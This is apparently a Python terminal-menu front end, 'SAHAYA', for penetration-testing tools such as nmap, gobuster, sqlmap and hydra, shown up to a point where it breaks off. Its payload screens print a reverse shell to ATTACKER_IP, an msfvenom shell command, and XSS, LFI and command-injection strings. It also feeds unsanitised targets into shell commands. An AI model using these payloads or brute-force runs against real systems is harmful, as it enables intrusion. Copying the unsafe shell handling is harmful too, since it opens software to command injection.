#!/usr/bin/env python3
"""
kd_fixed.py - SAHAYA (patched & improved)

This file is a fixed and improved version of the user's kd.py.
Key fixes & improvements made:
- Removed installer/uninstaller from main menu UI (still available via CLI flags and uninstall via System Info)
- Separated About and Info into distinct menu options
- Fixed indentation/definition errors (show_info moved inside class)
- Fixed fatal "manage_custom_commands" error by ensuring methods are defined inside SahayaTool
- Reworked main menu layout to use ListBox + Columns with weight sizing to avoid rendering size mismatch errors
- Improved dialog helpers, safer subprocess handling, clearer system info + uninstall confirmation inside System Info
- Minor UX improvements: clearer status updates, wrap output text, more robust save/export handling

This script is intended to be run with Python 3 and requires 'urwid'.
"""

import os
import sys
import json
import shutil
import subprocess
import threading
import re
from datetime import datetime

# UI toolkit
try:
    import urwid
except Exception:
    print("urwid is required. Install with: pip3 install urwid")
    sys.exit(1)

# ---------------------------
# Ensure symlink-safe repo dir
# ---------------------------
SCRIPT_PATH = os.path.realpath(__file__)
REPO_DIR = os.path.dirname(SCRIPT_PATH)
# change working dir to repo dir so saved/ and config are created inside repo
os.chdir(REPO_DIR)

# ---------------------------
# Utility Helpers
# ---------------------------

def timestamp():
    return datetime.now().strftime("%Y%m%d_%H%M%S")


def safe_write(path, text):
    try:
        with open(path, "w", encoding="utf-8") as f:
            f.write(text)
    except Exception:
        pass


# ---------------------------
# Main Sahaya Tool
# ---------------------------
class SahayaTool:
    def __init__(self):
        self.version = "2.0"
        # config & custom commands (normalized)
        self.config_file = os.path.join(REPO_DIR, "sahaya_config.json")
        self.custom_commands = self.load_custom_commands()

        # directories (always inside repo)
        self.repo_dir = REPO_DIR
        self.saved_dir = os.path.join(self.repo_dir, "saved")
        os.makedirs(self.saved_dir, exist_ok=True)

        # runtime & UI state
        self.target = ""
        self.port = ""
        self.main_loop = None
        self.main_widget = None
        self.status_text = urwid.Text("")
        # output_text supports wrapping to avoid layout overflows
        self.output_text = urwid.Text("", wrap='any')
        self.current_output = []
        self.save_outputs = False  # toggle to save every command output as text
        self.main_menu_callbacks = {}  # map numeric hotkeys -> callbacks

        # reports file
        self.reports_file = os.path.join(self.saved_dir, "reports.txt")
        self.init_reports()

        # wordlist hints (user can edit these)
        self.wordlist_paths = {
            "small": "/usr/share/dirb/wordlists/common.txt",
            "medium": "/usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt",
            "large": "/usr/share/seclists/Discovery/Web-Content/big.txt",
            "rockyou": "/usr/share/wordlists/rockyou.txt"
        }

    # ---------------------------
    # Config / Reports / Logging
    # ---------------------------
    def load_custom_commands(self):
        if os.path.exists(self.config_file):
            try:
                with open(self.config_file, "r", encoding="utf-8") as f:
                    data = json.load(f)
                # Normalize to { "categories": { ... } }
                if isinstance(data, dict):
                    if "categories" in data and isinstance(data["categories"], dict):
                        return data
                    else:
                        return {"categories": {"Imported": data}}
                elif isinstance(data, list):
                    cmds = {f"cmd{i+1}": {"cmd": c, "last_target": "", "last_run": ""} for i, c in enumerate(data)}
                    return {"categories": {"Imported": cmds}}
            except Exception:
                return {"categories": {}}
        return {"categories": {}}

    def save_custom_commands(self):
        try:
            with open(self.config_file, "w", encoding="utf-8") as f:
                json.dump(self.custom_commands, f, indent=2)
        except Exception:
            pass

    def init_reports(self):
        header = f"SAHAYA Reports v{self.version}\nGenerated: {datetime.now().isoformat()}\n{'='*60}\n"
        safe_write(self.reports_file, header)

    def log_to_reports(self, action, result="", status="INFO"):
        entry = f"[{datetime.now().isoformat()}] [{status}] {action}\n"
        if result:
            entry += f"{result}\n"
        entry += "-" * 60 + "\n"
        try:
            with open(self.reports_file, "a", encoding="utf-8") as f:
                f.write(entry)
        except Exception:
            pass

    def log_action(self, message):
        lf = os.path.join(self.saved_dir, f"activity_{datetime.now().strftime('%Y%m%d')}.log")
        entry = f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] {message}\n"
        try:
            with open(lf, "a", encoding="utf-8") as f:
                f.write(entry)
        except Exception:
            pass

    # ---------------------------
    # Execution & Output
    # ---------------------------
    def check_tool(self, tool):
        """Check if a tool exists; show install suggestion if common."""
        if shutil.which(tool) is None:
            suggestions = {
                "nmap": "sudo apt install -y nmap",
                "gobuster": "sudo apt install -y gobuster",
                "nikto": "sudo apt install -y nikto",
                "sqlmap": "sudo apt install -y sqlmap",
                "hydra": "sudo apt install -y hydra",
                "ffuf": "sudo apt install -y ffuf",
                "whatweb": "sudo apt install -y whatweb",
                "masscan": "sudo apt install -y masscan"
            }
            msg = f"Tool '{tool}' not found."
            if tool in suggestions:
                msg += f" Install suggestion: {suggestions[tool]}"
            self.update_output(msg)
            return False
        return True

    def execute_command(self, command, store=None, timeout=600, label=None):
        """Run a shell command (blocking inside a thread)"""
        tool = command.split()[0] if command.strip() else ""
        if tool and not shutil.which(tool) and tool not in ("bash", "sh", "python", "echo", "curl", "wget"):
            if not self.check_tool(tool):
                return None

        self.update_status(f"Executing: {label or command}")
        self.log_action(f"Executing: {command}")
        try:
            proc = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=timeout)
            out = (proc.stdout or "") + (proc.stderr or "")
            full = f"COMMAND: {command}\nRETURN: {proc.returncode}\n{out}"
            if store is not None and isinstance(store, list):
                store.append(full)
            else:
                self.current_output.append(full)

            if self.save_outputs:
                safe = re.sub(r'[^A-Za-z0-9_\-]', '_', (label or tool or "output"))[:60]
                fname = f"{safe}_{timestamp()}.txt"
                try:
                    with open(os.path.join(self.saved_dir, fname), "w", encoding="utf-8") as f:
                        f.write(full)
                except Exception:
                    pass

            display = out if len(out) < 10000 else out[:10000] + "\n... (truncated)"
            self.update_output(display)
            self.log_action(f"Completed command: {command} rc={proc.returncode}")
            return proc.stdout
        except subprocess.TimeoutExpired:
            msg = f"Timeout after {timeout}s: {command}"
            self.update_output(msg)
            self.log_action(msg)
            return None
        except Exception as e:
            self.update_output(f"Execution error: {e}")
            self.log_action(f"Execution error: {e}")
            return None

    def update_status(self, message):
        self.status_text.set_text(f"Status: {message}")
        try:
            if self.main_loop:
                self.main_loop.draw_screen()
        except Exception:
            pass

    def update_output(self, text):
        """Append to output pane (trim to keep UI snappy)"""
        self.current_output.append(text)
        if len(self.current_output) > 1000:
            self.current_output = self.current_output[-1000:]
        try:
            # only display last ~200 entries joined
            self.output_text.set_text("\n".join(self.current_output[-200:]))
            if self.main_loop:
                self.main_loop.draw_screen()
        except Exception:
            pass

    # ---------------------------
    # Dialogs & UI helpers
    # ---------------------------
    def show_error_dialog(self, message):
        def close(btn):
            self.main_loop.widget = self.main_widget
        txt = urwid.Text(str(message), wrap='any')
        btn = urwid.Button("OK", close)
        pile = urwid.Pile([txt, urwid.Divider(), urwid.Padding(btn, align='center')])
        fill = urwid.Filler(pile, valign='middle')
        self.main_loop.widget = urwid.Overlay(urwid.LineBox(fill, title="Error"), self.main_widget, align='center', width=('relative',60), valign='middle', height=('relative',30))

    def show_input_dialog(self, title, prompt, callback, default_text=""):
        def submit(btn):
            val = edit.get_edit_text()
            self.main_loop.widget = self.main_widget
            callback(val)
        def cancel(btn):
            self.main_loop.widget = self.main_widget
        edit = urwid.Edit(prompt + ": ", edit_text=default_text)
        submit_btn = urwid.Button("Submit", submit)
        cancel_btn = urwid.Button("Cancel", cancel)
        cols = urwid.Columns([submit_btn, cancel_btn], dividechars=2)
        pile = urwid.Pile([edit, urwid.Divider(), cols])
        fill = urwid.Filler(pile, valign='middle')
        self.main_loop.widget = urwid.Overlay(urwid.LineBox(fill, title=title), self.main_widget, align='center', width=('relative',60), valign='middle', height=('relative',30))

    def view_text(self, title, text):
        def back(btn):
            self.show_main_menu()
        txt = urwid.Text(text, wrap='any')
        back_btn = urwid.Button("Back", back)
        pile = urwid.Pile([txt, urwid.Divider(), urwid.Padding(back_btn, align='center')])
        self.main_loop.widget = urwid.LineBox(urwid.Filler(pile, valign='top'), title=title)

    def view_file(self, path, title):
        try:
            with open(path, "r", encoding="utf-8") as f:
                content = f.read()
            self.view_text(title, content)
        except Exception:
            self.view_text(title, "File not found or unreadable")

    # ---------------------------
    # Target utilities
    # ---------------------------
    def validate_target(self, target):
        if not target:
            return False, "empty"
        ip_re = r'^(\d{1,3}\.){3}\d{1,3}$'
        domain_re = r'^[a-zA-Z0-9][a-zA-Z0-9\.\-]{1,253}$'
        url_re = r'^https?://'
        if re.match(ip_re, target) or re.match(domain_re, target) or re.match(url_re, target):
            return True, "valid"
        return False, "invalid format"

    def set_target_dialog(self, post_callback=None):
        def got_target(val):
            v = val.strip()
            if not v:
                self.update_output("Target not set")
                self.show_main_menu()
                return
            valid, msg = self.validate_target(v)
            if not valid:
                self.update_output(f"Warning: {msg}; target still set.")
            self.target = v
            def got_port(p):
                p = p.strip()
                self.port = p if p.isdigit() else ""
                self.update_status(f"Target set: {self.target}{(':'+self.port) if self.port else ''}")
                if post_callback:
                    post_callback()
                else:
                    self.show_main_menu()
            self.show_input_dialog("Port", "Enter port (optional)", got_port, default_text=self.port)
        self.show_input_dialog("Set Target", "Enter target (domain/IP or URL) or 'back' to cancel", got_target, default_text=self.target)

    # ---------------------------
    # Installer / Uninstaller (CLI only)
    # ---------------------------
    def install(self):
        """Install system-wide command 'sahaya' (creates /usr/local/bin/sahaya)."""
        script_path = os.path.realpath(__file__)
        target_link = "/usr/local/bin/sahaya"
        print("[*] Installing sahaya system-wide. This requires sudo.")
        try:
            subprocess.run(["sudo", "rm", "-f", target_link], check=False)
            subprocess.run(["sudo", "ln", "-s", script_path, target_link], check=True)
            subprocess.run(["sudo", "chmod", "+x", target_link], check=True)
            print(f"[+] Installed. Run 'sahaya' from anywhere to launch the tool.")
        except Exception as e:
            print(f"[!] Install failed: {e}")

    def uninstall(self):
        """Remove system-wide sahaya symlink if it points to this script."""
        target_link = "/usr/local/bin/sahaya"
        try:
            if os.path.islink(target_link):
                link_target = os.path.realpath(target_link)
                if link_target == os.path.realpath(__file__):
                    subprocess.run(["sudo", "rm", "-f", target_link], check=True)
                    print("[+] Uninstalled sahaya.")
                else:
                    print("[!] /usr/local/bin/sahaya points elsewhere; not removed.")
            else:
                print("[!] /usr/local/bin/sahaya not present as a symlink.")
        except Exception as e:
            print(f"[!] Uninstall failed: {e}")

    # ---------------------------
    # Global input handler (q to quit, numeric shortcuts)
    # ---------------------------
    def handle_global_input(self, key):
        if isinstance(key, str) and key.lower() == 'q':
            raise urwid.ExitMainLoop()
        if isinstance(key, str) and hasattr(self, 'main_menu_callbacks'):
            if key in self.main_menu_callbacks:
                try:
                    self.main_menu_callbacks[key]()
                except Exception as e:
                    self.show_error_dialog(f"Menu action failed: {e}")
    def show_main_menu(self):
      # ASCII Header (cyan)
        ascii_art = urwid.Text(
    (
        'ascii_art',
        """
     ██      ███████      ██
   ████    ██     ██    ████
 █████   ██   S A H A Y A  ██   █████
   ████    ██     ██    ████
     ██      ███████      ██
        """
    ),
    align='center'
)

# Centered version text (red)
        version_text = urwid.Text(
    ('version_text', f"v{self.version}\n"),
    align='center'
)
# Final header = ASCII art + divider + version+quote
        header = urwid.Pile([ascii_art, urwid.Divider(), version_text])


        menu_items = [
                            ("[1] Automated Comprehensive Scan", self.automated_scan),
                            ("[2] RECONNAISSANCE & SCANNING", self.reconnaissance_menu),
                            ("[3] SPECIALIZED TESTING", self.testing_menu),
                            ("[4] EXPLOITATION & ACCESS", self.exploitation_menu),
                            ("[5] REPORTING & MISCELLANEOUS", self.reporting_menu),
                            ("Set Target", lambda b: self.set_target_dialog()),
                            ("About", lambda b: self.show_about()),
                            ("Quit (or press q)", lambda b: raise_(urwid.ExitMainLoop()))
                        ]

        # numeric mapping for first five options
        self.main_menu_callbacks = {str(i+1): cb for i, (lbl, cb) in enumerate(menu_items[:5])}

        buttons = []
        for lbl, cb in menu_items:
            b = urwid.Button(lbl, cb)
            buttons.append(urwid.AttrMap(b, 'menu', focus_map='menu_focus'))

        # Target info with last used targets
        last_used = []
        for cat, cmds in self.custom_commands.get("categories", {}).items():
            for name, info in cmds.items():
                if info.get("last_target"):
                    last_used.append(f"{name}@{cat}:{info.get('last_target')}")
        last_used_text = ", ".join(last_used[:5]) if last_used else "None"

        target_info = urwid.Text(
            f"Current Target: {self.target if self.target else 'Not set'} | "
            f"Last custom command targets: {last_used_text}",
            align='center'
        )

        # Left side: flexible ListBox (resizable)
        left_list = [header, urwid.Divider(), target_info, urwid.Divider()] + buttons
        left = urwid.ListBox(urwid.SimpleFocusListWalker(left_list))

        # Right side: output area
        right = urwid.LineBox(urwid.Filler(self.output_text, valign='top'), title="Output")

        cols = urwid.Columns([
            ('weight', 1, urwid.LineBox(left, title="Menu")),
            ('weight', 2, right)
        ], dividechars=1)

        footer = urwid.AttrMap(self.status_text, 'status')
        self.main_widget = urwid.Frame(body=cols, footer=footer)
        if self.main_loop:
            self.main_loop.widget = self.main_widget

    def build_palette(self):
        return [
            ('title', 'light cyan', ''),
            ('reversed', 'standout', ''),
            ('menu', 'white', 'dark blue'),
            ('menu_focus', 'white', 'dark red'),
             ('status', 'light gray', 'dark red'),
        ('ascii_art', 'light cyan', ''),
        ('version_text', 'dark red', ''),   # red text
            ('output', 'light gray', '')
        ]


    def run(self):
        """Run the TUI application"""
        self.update_status("SAHAYA TUI Ready")
        palette = self.build_palette()
        self.main_widget = urwid.Filler(urwid.Text("Loading..."), valign='middle')
        # Wire unhandled_input to global handler
        self.main_loop = urwid.MainLoop(self.main_widget, palette=palette, unhandled_input=self.handle_global_input)
        self.show_main_menu()
        try:
            self.main_loop.run()
        except KeyboardInterrupt:
            pass
    def automated_scan(self, button=None):
        if not self.target:
            msg = ("Automated Comprehensive Scan runs multiple phases (nmap, nikto, gobuster, etc).\n"
                   "No target set — set target to execute or view sample commands.")
            def set_t(btn):
                self.set_target_dialog(self.automated_scan)
            def view_s(btn):
                sample = ("Sample automated commands:\n"
                          "- nmap -sn <target>\n- nmap -sS --top-ports 1000 <target>\n"
                          f"- whatweb http://<target>\n- nikto -h http://<target>\n- gobuster dir -u http://<target> -w {self.wordlist_paths.get('small')}")
                self.view_text("Automated Scan - Sample", sample)
            pile = urwid.Pile([urwid.Text(msg), urwid.Divider(), urwid.Columns([urwid.Button("Set Target", set_t), urwid.Button("View Sample", view_s), urwid.Button("Back", lambda b: self.show_main_menu())])])
            self.main_loop.widget = urwid.LineBox(urwid.Filler(pile, valign='top'), title="Automated Scan")
            return
        store = []
        self.update_status("Starting automated comprehensive scan")
        def run_all():
            phases = [
                ("Net Discover", lambda: self.execute_command(f"nmap -sn {self.target}", store, label="NetDiscover")),
                ("Port Scan", lambda: self.execute_command(f"nmap -sS --top-ports 1000 -T4 {self.target}", store, label="PortScan")),
                ("Service Detect", lambda: self.execute_command(f"nmap -sS -sV -T4 {self.target}", store, label="ServiceDetect")),
                ("Web Scans", lambda: (self.execute_command(f"whatweb {('http://' + self.target) if not self.target.startswith('http') else self.target}", store, label="WhatWeb"), self.execute_command(f"nikto -h {('http://' + self.target) if not self.target.startswith('http') else self.target}", store, label="Nikto"))),
                ("Dir Discovery", lambda: self.execute_command(f"gobuster dir -u {('http://' + self.target) if not self.target.startswith('http') else self.target} -w {self.wordlist_paths.get('small')} -t 30", store, label="Gobuster"))
            ]
            for name, fn in phases:
                self.update_status(f"Phase: {name}")
                try:
                    fn()
                except Exception as e:
                    store.append(f"ERROR {name}: {e}")
            outname = os.path.join(self.saved_dir, f"comprehensive_{self.target.replace('/','_')}_{timestamp()}.txt")
            try:
                with open(outname, "w", encoding="utf-8") as f:
                    for s in store:
                        f.write(s + "\n" + ("-"*60) + "\n")
                self.update_output(f"Comprehensive scan saved to: {outname}")
                self.log_to_reports("Automated scan", f"Saved to {outname}")
            except Exception as e:
                self.update_output(f"Save failed: {e}")
        threading.Thread(target=run_all, daemon=True).start()
        self.show_main_menu()

    # ---------------------------
    # 2) RECONNAISSANCE & SCANNING
    # ---------------------------
    def reconnaissance_menu(self, button=None):
        items = [
            ("Network Port Scanning", self.network_scanning),
            ("Directory Bruteforce", self.directory_bruteforce),
            ("Subdomain Enumeration", self.subdomain_menu),
            ("DNS/WHOIS/Wayback", self.dns_whois_wayback),
            ("Technology Detection", self.tech_detection),
            ("Back", lambda b: self.show_main_menu())
        ]
        self._show_simple_menu("RECONNAISSANCE & SCANNING", items)

    def network_scanning(self, button=None):
        options = [
            ("Quick (top 1000 ports)", lambda b: self._run_nmap("quick")),
            ("Service detect (-sV)", lambda b: self._run_nmap("service")),
            ("Full scan (all ports)", lambda b: self._run_nmap("full")),
            ("Back", lambda b: self.reconnaissance_menu())
        ]
        self._show_simple_menu("Network Scanning", options)

    def _run_nmap(self, mode):
        cmd_map = {
            "quick": "nmap -T4 --top-ports 1000 {t}",
            "service": "nmap -sS -sV -T4 {t}",
            "full": "nmap -p- -A -T4 {t}"
        }
        sample = cmd_map.get(mode).format(t="<target>")
        if not self.target:
            self.view_text("Nmap Sample", f"Sample: {sample}\nSet target to execute.")
            return
        cmd = cmd_map.get(mode).format(t=self.target)
        threading.Thread(target=lambda: self.execute_command(cmd, timeout=900, label=f"Nmap_{mode}"), daemon=True).start()
        self.show_main_menu()

    def directory_bruteforce(self, button=None):
        options = [
            ("Gobuster (small)", lambda b: self._run_dir("small")),
            ("Gobuster (medium)", lambda b: self._run_dir("medium")),
            ("FFUF (fast fuzz)", lambda b: self._run_ffuf()),
            ("Back", lambda b: self.reconnaissance_menu())
        ]
        self._show_simple_menu("Directory Bruteforce", options)

    def _run_dir(self, size_key):
        url = (self.target if self.target.startswith("http") else f"http://{self.target}") if self.target else ""
        if not url:
            sample = f"gobuster dir -u http://example.com -w {self.wordlist_paths.get(size_key)} -t 30"
            self.view_text("Gobuster Sample", f"Sample command (target not set):\n{sample}")
            return
        wordlist = self.wordlist_paths.get(size_key)
        cmd = f"gobuster dir -u {url} -w {wordlist} -t 30"
        threading.Thread(target=lambda: self.execute_command(cmd, timeout=1200, label=f"Gobuster_{size_key}"), daemon=True).start()
        self.show_main_menu()

    def _run_ffuf(self):
        url = (self.target if self.target.startswith("http") else f"http://{self.target}") if self.target else ""
        if not url:
            sample = f"ffuf -u http://example.com/FUZZ -w {self.wordlist_paths.get('medium')}"
            self.view_text("FFUF Sample", sample)
            return
        cmd = f"ffuf -u {url}/FUZZ -w {self.wordlist_paths.get('medium')} -c"
        threading.Thread(target=lambda: self.execute_command(cmd, timeout=1200, label="FFUF"), daemon=True).start()
        self.show_main_menu()

    def subdomain_menu(self, button=None):
        options = [
            ("View sample subdomain commands", lambda b: self.view_text("Subdomain Samples", "subfinder -d example.com\namass enum -d example.com\nsublist3r -d example.com")),
            ("Run subfinder/amass (if installed)", self.run_subdomain_enum),
            ("Back", lambda b: self.reconnaissance_menu())
        ]
        self._show_simple_menu("Subdomain Enumeration", options)

    def run_subdomain_enum(self, button=None):
        if not self.target:
            self.view_text("Subdomain Sample", "subfinder -d example.com")
            return
        cmds = [f"subfinder -d {self.target}", f"amass enum -d {self.target}"]
        for c in cmds:
            if shutil.which(c.split()[0]):
                threading.Thread(target=lambda cmd=c: self.execute_command(cmd, timeout=900, label=cmd.split()[0]), daemon=True).start()
            else:
                self.update_output(f"Tool missing: {c.split()[0]} (skipped)")
        self.show_main_menu()

    def dns_whois_wayback(self, button=None):
        options = [
            ("DNS Recon (dnsrecon/dig)", lambda b: self._do_dns_recon()),
            ("WHOIS Lookup", lambda b: self._do_whois()),
            ("Wayback URLs (view/run)", lambda b: self._do_wayback()),
            ("Back", lambda b: self.reconnaissance_menu())
        ]
        self._show_simple_menu("DNS / WHOIS / Wayback", options)

    def _do_dns_recon(self):
        if not self.target:
            self.view_text("DNS Sample", "dnsrecon -d example.com\n dig example.com ANY")
            return
        threading.Thread(target=lambda: self.execute_command(f"dnsrecon -d {self.target}", timeout=300, label="DNSRecon"), daemon=True).start()
        threading.Thread(target=lambda: self.execute_command(f"dig {self.target} ANY", timeout=60, label="dig"), daemon=True).start()
        self.show_main_menu()

    def _do_whois(self):
        if not self.target:
            self.view_text("WHOIS Sample", "whois example.com")
            return
        threading.Thread(target=lambda: self.execute_command(f"whois {self.target}", timeout=60, label="whois"), daemon=True).start()
        self.show_main_menu()

    def _do_wayback(self):
        if not self.target:
            self.view_text("Wayback Sample", "curl -s 'http://web.archive.org/cdx/search/cdx?url=example.com&output=text&fl=original&collapse=urlkey'")
            return
        threading.Thread(target=lambda: self.execute_command(f"curl -s 'http://web.archive.org/cdx/search/cdx?url={self.target}&output=text&fl=original&collapse=urlkey'", timeout=120, label="wayback"), daemon=True).start()
        self.show_main_menu()

    def tech_detection(self, button=None):
        if not self.target:
            self.view_text("WhatWeb Sample", "whatweb http://example.com\ncurl -I http://example.com")
            return
        url = self.target if self.target.startswith("http") else f"http://{self.target}"
        threading.Thread(target=lambda: self.execute_command(f"whatweb {url}", timeout=120, label="whatweb"), daemon=True).start()
        self.show_main_menu()

    # ---------------------------
    # 3) SPECIALIZED TESTING
    # ---------------------------
    def testing_menu(self, button=None):
        items = [
            ("Web Vulnerability Scans (Nikto, WhatWeb)", self.web_vuln_menu),
            ("SQL Injection (sqlmap)", self.sql_injection_menu),
            ("XSS / LFI / Command Injection payloads", self.payloads_menu),
            ("Back", lambda b: self.show_main_menu())
        ]
        self._show_simple_menu("SPECIALIZED TESTING", items)

    def web_vuln_menu(self, button=None):
        options = [
            ("Nikto basic", lambda b: self._run_nikto()),
            ("WhatWeb + Nikto", lambda b: self._run_whatweb_nikto()),
            ("SSL tests (nmap ssl scripts)", lambda b: self._run_ssl_tests()),
            ("Back", lambda b: self.testing_menu())
        ]
        self._show_simple_menu("Web Vulnerability Scans", options)

    def _run_nikto(self):
        if not self.target:
            self.view_text("Nikto Sample", "nikto -h http://example.com")
            return
        url = self.target if self.target.startswith("http") else f"http://{self.target}"
        threading.Thread(target=lambda: self.execute_command(f"nikto -h {url}", timeout=600, label="Nikto"), daemon=True).start()
        self.show_main_menu()

    def _run_whatweb_nikto(self):
        if not self.target:
            self.view_text("WhatWeb+Nikto Sample", "whatweb http://example.com ; nikto -h http://example.com")
            return
        url = self.target if self.target.startswith("http") else f"http://{self.target}"
        threading.Thread(target=lambda: self.execute_command(f"whatweb {url}", timeout=120, label="WhatWeb"), daemon=True).start()
        threading.Thread(target=lambda: self.execute_command(f"nikto -h {url}", timeout=600, label="Nikto"), daemon=True).start()
        self.show_main_menu()

    def _run_ssl_tests(self):
        if not self.target:
            self.view_text("SSL Test Sample", "nmap --script ssl-cert,ssl-enum-ciphers -p 443 example.com")
            return
        threading.Thread(target=lambda: self.execute_command(f"nmap --script ssl-cert,ssl-enum-ciphers -p 443 {self.target}", timeout=600, label="SSLTest"), daemon=True).start()
        self.show_main_menu()

    def sql_injection_menu(self, button=None):
        def run_sql(url):
            if not url:
                self.view_text("SQLMap Sample", "sqlmap -u 'http://example.com/?id=1' --batch --dbs")
                return
            base = f"sqlmap -u \"{url}\" --batch --random-agent"
            threading.Thread(target=lambda: self.execute_command(base + " --dbs", timeout=1800, label="sqlmap"), daemon=True).start()
            self.show_main_menu()
        self.show_input_dialog("SQL Injection", "Enter target URL (e.g. http://example.com/item.php?id=1) or leave blank to view sample", run_sql, default_text="")

    def payloads_menu(self, button=None):
        items = [
            ("XSS payloads", lambda b: self.view_text("XSS Payloads", "<script>alert(1)</script>\n<img src=x onerror=alert(1)>") ),
            ("LFI payloads", lambda b: self.view_text("LFI Payloads", "../../../etc/passwd\n..%2f..%2fetc%2fpasswd")),
            ("Command injection payloads", lambda b: self.view_text("Cmd Injection", ";id\n|whoami\n`ls`")),
            ("Back", lambda b: self.testing_menu())
        ]
        self._show_simple_menu("Payloads", items)

    # ---------------------------
    # 4) EXPLOITATION & ACCESS
    # ---------------------------
    def exploitation_menu(self, button=None):
        items = [
            ("Password Attacks (hydra sample/run)", self.password_attack_menu),
            ("Reverse shell & payloads", self.payload_generation_menu),
            ("Custom Commands Manager", self.manage_custom_commands),
            ("Back", lambda b: self.show_main_menu())
        ]
        self._show_simple_menu("EXPLOITATION & ACCESS", items)

    def password_attack_menu(self, button=None):
        if not self.target:
            self.view_text("Hydra Sample", "hydra -L users.txt -P pass.txt <target> ssh")
            return
        def run_hydra(confirm):
            if confirm.strip().lower() == "yes":
                cmd = f"hydra -L users.txt -P pass.txt {self.target} ssh"
                threading.Thread(target=lambda: self.execute_command(cmd, timeout=3600, label="Hydra"), daemon=True).start()
            self.show_main_menu()
        self.show_input_dialog("Hydra Run", "Type 'yes' to run hydra (destructive/illegal if unauthorized)", run_hydra, default_text="no")

    def payload_generation_menu(self, button=None):
        items = [
            ("View reverse shell payloads", lambda b: self.view_text("Reverse Shells", "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1\npython -c '...socket...connect'")),
            ("msfvenom sample commands", lambda b: self.view_text("msfvenom", "msfvenom -p linux/x86/shell_reverse_tcp LHOST=IP LPORT=4444 -f elf > shell.elf")),
            ("Back", lambda b: self.exploitation_menu())
        ]
        self._show_simple_menu("Payloads & Shells", items)

    # ---------------------------
    # 5) REPORTING & MISCELLANEOUS
    # ---------------------------
    def reporting_menu(self, button=None):
        items = [
            ("View Report", lambda b: self.view_file(self.reports_file, "Current Report")),
            ("Export Report (JSON)", self.export_report_json),
            ("Export Report (HTML)", self.export_report_html),
            ("Toggle Save Outputs", self.toggle_save_outputs),
            ("Cheatsheet", lambda b: self.view_cheatsheet()),
            ("Full Guide", lambda b: self.view_guide()),
            ("System Info / Tools", lambda b: self.show_system_info()),
            ("Back", lambda b: self.show_main_menu())
        ]
        self._show_simple_menu("REPORTING & MISCELLANEOUS", items)

    def export_report_json(self, button=None):
        data = {"version": self.version, "target": self.target, "timestamp": datetime.now().isoformat(), "outputs": self.current_output[-50:]}
        out = os.path.join(self.saved_dir, f"report_{timestamp()}.json")
        try:
            with open(out, "w", encoding="utf-8") as f:
                json.dump(data, f, indent=2)
            self.update_output(f"Exported JSON report: {out}")
        except Exception as e:
            self.update_output(f"Export failed: {e}")

    def export_report_html(self, button=None):
        try:
            with open(self.reports_file, "r", encoding="utf-8") as f:
                content = f.read()
            html = f"<html><body><pre>{content}</pre></body></html>"
            out = os.path.join(self.saved_dir, f"report_{timestamp()}.html")
            with open(out, "w", encoding="utf-8") as f:
                f.write(html)
            self.update_output(f"Exported HTML report: {out}")
        except Exception as e:
            self.update_output(f"Export failed: {e}")

    def toggle_save_outputs(self, button=None):
        self.save_outputs = not self.save_outputs
        self.update_output(f"Save outputs set to {'ON' if self.save_outputs else 'OFF'}")
        self.show_main_menu()

    def view_cheatsheet(self):
        cheatsheet = (
            "WEB PENETRATION CHEATSHEET\n"
            "Recon:\n - subfinder -d target\n - amass enum -d target\n"
            "Scanning:\n - nmap -T4 -p- target\n - gobuster dir -u http://target -w wordlist\n"
            "Testing payloads:\n - XSS: <script>alert(1)</script>\n - LFI: ../../../etc/passwd\n"
        )
        self.view_text("Cheatsheet", cheatsheet)

    def view_guide(self):
        guide = (
            "Complete guide (short):\n"
            "1. Reconnaissance\n2. Scanning\n3. Vulnerability Assessment\n4. Exploitation\n5. Reporting\n\nAlways get authorization before testing."
        )
        self.view_text("Full Guide", guide)

    def show_system_info(self):
        tools = ["nmap", "gobuster", "nikto", "sqlmap", "hydra", "ffuf", "whatweb", "masscan"]
        info = f"System info:\nPython: {sys.version}\nWorkdir: {os.getcwd()}\nSaved dir: {self.saved_dir}\n\nTools:\n"
        for t in tools:
            status = "Installed" if shutil.which(t) else "Missing (install with apt/pip)"
            info += f" - {t}: {status}\n"

        info += "\nType 'yes' and press Submit to uninstall the sahaya symlink (if it points to this script). Leave blank to cancel."

        def confirm_uninstall(val):
            if val.strip().lower() == "yes":
                # call uninstall (CLI uninstall will require sudo and will attempt removal)
                try:
                    self.uninstall()
                    self.update_output("Uninstall attempted (see console).")
                except Exception as e:
                    self.update_output(f"Uninstall failed: {e}")
            self.show_main_menu()

        self.show_input_dialog("System Info", info, confirm_uninstall, default_text="")
    # ---------------------------
    # Custom Commands Manager
    # ---------------------------
    def manage_custom_commands(self, button=None):
        items = [
            ("Add command", self.add_custom_command_prompt),
            ("List commands", self.list_custom_commands_menu),
            ("Run command", self.run_custom_command_menu),
            ("Delete command", self.delete_custom_command_menu),
            ("Export commands (JSON)", self.export_commands_prompt),
            ("Import commands (JSON)", self.import_commands_prompt),
            ("Back", lambda b: self.show_main_menu())
        ]
        self._show_simple_menu("Custom Commands Manager", items)

    def add_custom_command_prompt(self):
        def got_category(cat):
            category = cat.strip()
            if not category:
                self.show_error_dialog("Category required")
                return
            self.custom_commands.setdefault("categories", {})
            self.custom_commands["categories"].setdefault(category, {})

            def got_name(name):
                nm = name.strip()
                if not nm:
                    self.show_error_dialog("Name required")
                    return
                if self.command_name_exists(nm):
                    self.show_error_dialog("Duplicate command name exists; pick another")
                    return

                def got_cmd(cmdstr):
                    if not cmdstr.strip():
                        self.show_error_dialog("Command string required")
                        return
                    entry = {"cmd": cmdstr.strip(), "last_target": "", "last_run": ""}
                    self.custom_commands["categories"].setdefault(category, {})[nm] = entry
                    self.save_custom_commands()
                    self.update_output(f"Added custom command '{nm}' in '{category}'")
                    self.show_main_menu()
                self.show_input_dialog("Command String", "Enter command (use {target})", got_cmd)
            self.show_input_dialog("Command Name", "Enter unique command name", got_name)
        self.show_input_dialog("Category", "Enter category name (e.g., Scanning)", got_category)

    def command_name_exists(self, name):
        for c, cmds in self.custom_commands.get("categories", {}).items():
            if name in cmds:
                return True
        return False

    def list_custom_commands_menu(self):
        cats = list(self.custom_commands.get("categories", {}).keys())
        if not cats:
            self.show_error_dialog("No categories/commands")
            return
        def show_cat(cat):
            if not cat:
                return
            entries = self.custom_commands["categories"].get(cat, {})
            if not entries:
                self.show_error_dialog("No commands in this category")
                return
            lines = []
            for nm, info in entries.items():
                lines.append(f"Name: {nm}")
